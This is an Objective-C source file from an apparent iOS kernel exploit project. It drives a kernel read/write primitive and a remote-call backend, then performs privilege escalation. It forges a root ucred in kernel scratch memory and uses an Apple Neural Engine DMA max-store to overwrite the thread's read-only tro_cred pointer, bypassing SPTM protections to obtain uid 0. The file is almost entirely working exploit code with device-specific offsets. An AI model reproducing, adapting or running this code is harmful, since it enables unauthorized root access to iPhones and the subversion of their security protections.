#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>
#import <mach/mach.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <stdio.h>
#import <dispatch/dispatch.h>

static void DemoLog(NSString* line) {
    NSLog(@"[Demo] %{public}@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}

#pragma mark - ROOT (ANE max store: thread_ro tro_cred -> fake ucred in writable scratch)

// iOS 27 keeps ucred, proc_ro and thread_ro in SPTM read-only zones; ordinary
// kernel stores (including the socket carrier) cannot write them. Two ANE
// store templates were measured on this iPhone15,3 / 24A446 (ANE subtype 6,
// redirect geometry):
//   max  template: *addr = max(*addr, value)  (0 -> pattern ok; all-ones stays)
//   zero template: stores programHandle + 2   (0x1e7a -> 0x1e7c, ...), not 0
// Only the monotonic max store is usable, so this build tests the decisive
// question: can an ANE DMA store reach an SPTM read-only page?
// A fake ucred (uid/ruid/svuid/gid 0, copied from our own ucred) is placed in
// the writable KRW scratch area, whose address is numerically larger than our
// real ucred (0xfffffff0... > 0xffffffe0...). kauth_cred_get() returns
// thread_ro->tro_cred with no zone check, so max-writing tro_cred to the
// scratch address makes getuid()/geteuid() return 0 if the store lands.

static BOOL RootReadBytes(uint64_t address, void* output, size_t size) {
    return krw_kreadbuf(address, output, size) == KRWStatusOK;
}

static uint64_t RootU64(const uint8_t* bytes, size_t off) {
    uint64_t value = 0;
    memcpy(&value, bytes + off, sizeof(value));
    return value;
}

static uint32_t RootU32(const uint8_t* bytes, size_t off) {
    uint32_t value = 0;
    memcpy(&value, bytes + off, sizeof(value));
    return value;
}

static NSString* RootHex(const uint8_t* bytes, size_t length) {
    NSMutableString* text = [NSMutableString stringWithCapacity:length * 2];
    for (size_t i = 0; i < length; ++i) [text appendFormat:@"%02x", bytes[i]];
    return text;
}

// struct ucred (XNU 27):
//   +0x00 struct ucred_rw *cr_rw  (backref: cr_rw->crw_cred == cred)
//   +0x10 u_long cr_ref
//   +0x18 uid_t cr_uid, cr_ruid, cr_svuid
//   +0x24 u_short cr_ngroups, __cr_padding
//   +0x28 gid_t cr_groups[NGROUPS=16]
//   +0x68 gid_t cr_rgid, cr_svgid
//   +0x70 uid_t cr_gmuid, int cr_flags
//   +0x78 struct label *cr_label
static BOOL RootValidateCred(uint64_t address, uid_t expectedUid, BOOL requireBackref, uint64_t* rwOut) {
    uint8_t b[0x80];
    if (!RootReadBytes(address, b, sizeof(b))) return NO;
    uint64_t ref = RootU64(b, 0x10);
    if (ref == 0 || ref >= 0x00ffffffULL) return NO;
    if (RootU32(b, 0x18) != (uint32_t)expectedUid ||
        RootU32(b, 0x1c) != (uint32_t)expectedUid ||
        RootU32(b, 0x20) != (uint32_t)expectedUid) return NO;
    uint16_t ngroups = 0;
    memcpy(&ngroups, b + 0x24, sizeof(ngroups));
    if (ngroups > 16) return NO;
    uint64_t rw = RCDemoPointerForAccess(RootU64(b, 0x00));
    if (rw && !RCDemoKernelPointer(rw)) rw = 0;
    uint64_t backref = 0;
    BOOL hasBackref = rw && RootReadBytes(rw + 0x08, &backref, sizeof(backref)) && backref == address;
    if (requireBackref && !hasBackref) return NO;
    uint64_t label = RootU64(b, 0x78);
    if (label && !RCDemoKernelPointer(RCDemoPointerForAccess(label))) return NO;
    if (rwOut) *rwOut = rw;
    return YES;
}

// Copies our own ucred and zeroes the identity fields: cr_uid, cr_ruid,
// cr_svuid, cr_ngroups=1 with cr_groups[0]=0 (cr_gid), cr_rgid, cr_svgid.
// cr_ref is raised so a stray unref cannot drive it to zero. cr_rw and
// cr_label are kept from the real ucred so MAC checks stay on valid objects.
static void RootBuildFakeCred(const uint8_t* own, uint8_t* out, size_t size) {
    memcpy(out, own, size);
    uint64_t v = 0;
    v = 0x100000ULL;            memcpy(out + 0x10, &v, 8);  // cr_ref
    v = 0;                      memcpy(out + 0x18, &v, 8);  // cr_uid = cr_ruid = 0
    v = 0x0000000100000000ULL;  memcpy(out + 0x20, &v, 8);  // cr_svuid = 0, cr_ngroups = 1
    v = 0;                      memcpy(out + 0x28, &v, 8);  // cr_groups[0] = cr_groups[1] = 0
    v = 0;                      memcpy(out + 0x68, &v, 8);  // cr_rgid = cr_svgid = 0
}

void RootRun(void (^log)(NSString*), void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    void (^emit)(NSString*) = [^(NSString* line) {
        NSLog(@"[Root] %{public}@", line);
        if (log) log(line);
    } copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      emit(@"start: ANE max-store tro_cred -> scratch fake ucred");
      int status = krw_init(^(NSString* line) { emit(line); });
      if (status != KRWStatusOK) {
          emit([NSString stringWithFormat:@"krw_init failed (%d): %@", status, krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      KRWKernelLayout kernelLayout = {0};
      if (krw_resolved_layout(&kernelLayout) != KRWStatusOK) {
          emit(@"resolved layout unavailable");
          krw_deinit();
          finish(NO);
          return;
      }
      uint64_t scratch = kernelLayout.scratchBase + info.kernelSlide;
      emit([NSString stringWithFormat:@"krw ready slide=%#llx scratch=%#llx", info.kernelSlide, scratch]);
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          emit([NSString stringWithFormat:@"layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      const RCDemoLayout* layout = RCDemoCurrentLayout();
      emit([NSString stringWithFormat:@"layout ok vaBits=%u thread_t_tro=%#x", layout ? layout->kernel_va_bits : 0u, layout ? layout->thread_t_tro : 0u]);

      pid_t pid = getpid();
      uid_t uid = getuid();
      gid_t gid = getgid();
      uint64_t proc = 0, task = 0, mainThread = 0, mainThreadRO = 0;
      uint32_t ctid = 0;
      if (!RCDemoResolveProcByPID(pid, &proc) || !RCDemoResolveTaskForProc(proc, &task, &mainThread, &mainThreadRO, &ctid)) {
          emit(@"proc/task/thread resolution failed");
          krw_deinit();
          finish(NO);
          return;
      }
      // Resolve the calling worker thread's own kobject: getuid() below runs
      // on this thread, so its thread_ro is the one that must be changed.
      mach_port_t selfPort = mach_thread_self();
      uint64_t thread = 0, threadRO = 0;
      if (!RCDemoResolvePortKobject(task, selfPort, &thread) || !thread || !RCDemoKernelPointer(thread)) {
          emit([NSString stringWithFormat:@"current thread kobject resolution failed (port=%#x)", selfPort]);
          krw_deinit();
          finish(NO);
          return;
      }
      uint32_t t_roFieldOff = layout ? layout->thread_t_tro : 0;
      if (!t_roFieldOff || !RootReadBytes(thread + t_roFieldOff, &threadRO, sizeof(threadRO)) || !threadRO || !RCDemoKernelPointer(threadRO)) {
          emit(@"current thread t_ro read failed");
          krw_deinit();
          finish(NO);
          return;
      }
      emit([NSString stringWithFormat:@"pid=%d uid=%d gid=%d selfThread=%#llx threadRO=%#llx", pid, uid, gid, thread, threadRO]);

      // Locate our own ucred through the thread_ro dump: tro_cred at +0x8.
      uint8_t tro[0xc0];
      if (!RootReadBytes(threadRO, tro, sizeof(tro))) {
          emit(@"thread_ro unreadable");
          krw_deinit();
          finish(NO);
          return;
      }
      uint64_t ownCred = 0;
      uint32_t ownSlot = 0;
      for (size_t off = 0; off + 8 <= sizeof(tro); off += 8) {
          uint64_t candidate = RCDemoPointerForAccess(RootU64(tro, off));
          if (!candidate || !RCDemoKernelPointer(candidate)) continue;
          if (!RootValidateCred(candidate, uid, YES, NULL)) continue;
          ownCred = candidate;
          ownSlot = (uint32_t)off;
          break;
      }
      if (!ownCred) {
          emit([NSString stringWithFormat:@"own ucred not found in thread_ro dump=%@", RootHex(tro, 0x60)]);
          krw_deinit();
          finish(NO);
          return;
      }
      emit([NSString stringWithFormat:@"own cred=%#llx slot=%#x", ownCred, ownSlot]);

      // Fake ucred lives in the writable scratch area at scratch + 0x2000.
      const size_t credSize = 0xa0;
      uint64_t fakeCred = scratch + 0x2000;
      if (fakeCred <= ownCred) {
          emit([NSString stringWithFormat:@"scratch fake cred %#llx not above own cred %#llx", fakeCred, ownCred]);
          krw_deinit();
          finish(NO);
          return;
      }
      uint8_t ownBytes[0xa0], fakeBytes[0xa0];
      if (!RootReadBytes(ownCred, ownBytes, sizeof(ownBytes))) {
          emit(@"own ucred unreadable");
          krw_deinit();
          finish(NO);
          return;
      }
      RootBuildFakeCred(ownBytes, fakeBytes, sizeof(fakeBytes));
      BOOL wroteFake = YES;
      for (size_t off = 0; off < credSize; off += 8) {
          uint64_t word = 0;
          memcpy(&word, fakeBytes + off, 8);
          int st = krw_kwrite64(fakeCred + off, word);
          if (st != KRWStatusOK) {
              emit([NSString stringWithFormat:@"fake cred write +%#zx failed st=%d err=%@", off, st, krw_last_error()]);
              wroteFake = NO;
              break;
          }
      }
      if (!wroteFake) {
          krw_deinit();
          finish(NO);
          return;
      }
      uint8_t verify[0xa0];
      BOOL verifyOK = RootReadBytes(fakeCred, verify, sizeof(verify)) &&
                      RootU32(verify, 0x18) == 0 && RootU32(verify, 0x1c) == 0 &&
                      RootU32(verify, 0x20) == 0 && RootU64(verify, 0x28) == 0 &&
                      RootU64(verify, 0x78) == RootU64(ownBytes, 0x78);
      emit([NSString stringWithFormat:@"fake cred=%#llx verify=%d uid=%u ruid=%u svuid=%u g0=%u", fakeCred, verifyOK,
            RootU32(verify, 0x18), RootU32(verify, 0x1c), RootU32(verify, 0x20), RootU32(verify, 0x28)]);
      if (!verifyOK) {
          emit(@"fake cred verify failed");
          krw_deinit();
          finish(NO);
          return;
      }

      // tro_cred = thread_ro + 0x8; max-store the larger fake cred address.
      uint64_t troCredAddr = threadRO + (ownSlot ? ownSlot : 0x8);
      int swapStatus = krw_kmax64_ane(troCredAddr, fakeCred);
      NSString* swapErr = swapStatus == KRWStatusOK ? @"" : krw_last_error();
      uint64_t troAfter = 0;
      RootReadBytes(troCredAddr, &troAfter, 8);
      emit([NSString stringWithFormat:@"max tro_cred st=%d err=%@ after=%#llx", swapStatus, swapErr, troAfter]);
      if (swapStatus != KRWStatusOK || troAfter != fakeCred) {
          emit(@"ANE max store did not reach the SPTM read-only thread_ro page");
          krw_deinit();
          finish(NO);
          return;
      }
      uid_t finalUid = getuid(), finalEuid = geteuid();
      gid_t finalGid = getgid(), finalEgid = getegid();
      emit([NSString stringWithFormat:@"after swap uid=%d euid=%d gid=%d egid=%d", finalUid, finalEuid, finalGid, finalEgid]);
      int rootAccess = access("/private/var/root", R_OK | X_OK);
      emit([NSString stringWithFormat:@"access(/private/var/root)=%d errno=%d", rootAccess, errno]);
      BOOL passed = (finalUid == 0 && finalEuid == 0);
      emit(passed ? @"ROOT OK: tro_cred max-swapped to scratch fake ucred" : @"ROOT FAILED: uid not 0 after swap");
      krw_deinit();
      finish(passed);
    });
}
